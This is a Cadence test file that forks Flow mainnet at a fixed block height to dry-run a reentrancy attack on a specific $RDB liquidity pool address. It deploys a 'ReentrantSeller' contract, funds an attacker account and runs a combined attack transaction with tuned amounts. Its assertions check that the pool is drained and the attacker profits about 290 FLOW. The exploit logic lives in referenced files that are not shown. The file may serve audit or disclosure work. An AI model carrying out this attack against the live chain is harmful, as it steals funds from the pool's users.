#test_fork(network: "mainnet", height: 175445626)
import Test

// Dry-run fork proof for the atomic combined transaction on $RDB pool at Flow height 175445626.
// run.sh copies the package to /tmp and replaces the 0xATTACKER placeholder in tx/attack_combined.cdc
// with the deterministic first Test.createAccount() address 0xccbb1d712c6047e3 at this fork height.
access(all) fun testAtomicCombinedRDB() {
    let coinAddr = 0x84509c2a28c0de41 as Address
    let attacker = Test.createAccount()
    let svc = Test.serviceAccount()

    let attackCode = Test.readFile("contracts/ReentrantSeller.cdc")
    Test.expect(
        Test.executeTransaction(
            Test.Transaction(
                code: Test.readFile("tx/deploy_attack.cdc"),
                authorizers: [attacker.address],
                signers: [attacker],
                arguments: [attackCode]
            )
        ),
        Test.beSucceeded()
    )
    Test.expect(
        Test.executeTransaction(
            Test.Transaction(
                code: Test.readFile("tx/fund.cdc"),
                authorizers: [svc.address],
                signers: [svc],
                arguments: [900.0, attacker.address]
            )
        ),
        Test.beSucceeded()
    )

    let before = Test.executeScript(Test.readFile("scripts/get_flow_balance.cdc"), [attacker.address]).returnValue! as! UFix64
    let pool0 = Test.executeScript(Test.readFile("scripts/pool_flow.cdc"), [coinAddr]).returnValue! as! UFix64

    Test.expect(
        Test.executeTransaction(
            Test.Transaction(
                code: Test.readFile("tx/attack_combined.cdc"),
                authorizers: [attacker.address],
                signers: [attacker],
                arguments: [coinAddr, 882.46438280, UInt64(3), 292985.66737120]
            )
        ),
        Test.beSucceeded()
    )

    let after = Test.executeScript(Test.readFile("scripts/get_flow_balance.cdc"), [attacker.address]).returnValue! as! UFix64
    let pool1 = Test.executeScript(Test.readFile("scripts/pool_flow.cdc"), [coinAddr]).returnValue! as! UFix64

    log("before="); log(before)
    log("after="); log(after)
    log("pool0="); log(pool0)
    log("pool1="); log(pool1)

    assert(pool0 == 301.32536912, message: "unexpected pinned pool flow")
    assert(pool1 < 1.0, message: "pool not drained")
    assert(after > before + 290.0, message: "attacker did not profit expected ~290.86775879 FLOW")
}
